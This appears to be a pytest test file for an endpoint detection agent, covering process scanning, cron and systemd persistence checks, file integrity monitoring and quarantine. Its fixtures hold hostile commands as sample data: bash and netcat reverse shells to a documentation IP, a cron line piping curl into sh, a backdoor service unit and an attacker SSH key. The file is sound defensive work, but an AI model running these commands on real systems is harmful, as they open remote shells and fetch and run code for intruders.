from pathlib import Path

from edr_agent import check_fim, quarantine_file, scan_persistence, scan_processes


def test_scan_processes_detects_reverse_shells():
    procs = [
        "101 root /usr/sbin/sshd -D",
        "202 www-data bash -i >& /dev/tcp/198.51.100.42/4444 0>&1",
        "303 nobody nc -e /bin/sh 198.51.100.42 9001",
    ]
    alerts = scan_processes(procs)
    assert len(alerts) == 2
    assert alerts[0]["mitre_technique"] == "T1059.004"
    assert alerts[1]["severity"] == "CRITICAL"


def test_scan_persistence_detects_cron_and_systemd(tmp_path: Path):
    cron_file = tmp_path / "evil_cron"
    cron_file.write_text("*/5 * * * * root curl -s http://198.51.100 | sh\n")
    svc_file = tmp_path / "backdoor.service"
    svc_file.write_text("[Service]\nExecStart=/tmp/hidden_agent --c2\n")
    alerts = scan_persistence([cron_file, svc_file])
    assert len(alerts) == 2
    techniques = {a["mitre_technique"] for a in alerts}
    assert techniques == {"T1053.003", "T1543.002"}


def test_fim_detects_tampering(tmp_path: Path):
    target = tmp_path / "authorized_keys"
    baseline = tmp_path / "baseline.json"
    target.write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 legit@host\n")
    assert check_fim([target], baseline, init=True) == []
    target.write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 attacker@evil\n")
    alerts = check_fim([target], baseline, init=False)
    assert len(alerts) == 1
    assert alerts[0]["rule_id"] == "EDR-FIM-002"


def test_quarantine_file_moves_and_locks(tmp_path: Path):
    dropper = tmp_path / "payload.bin"
    vault = tmp_path / "vault"
    dropper.write_text("#!/bin/sh\necho pwned\n")
    res = quarantine_file(dropper, vault, dry_run=False)
    assert res["action"] == "QUARANTINED"
    assert not dropper.exists()
    assert Path(res["destination"]).exists()
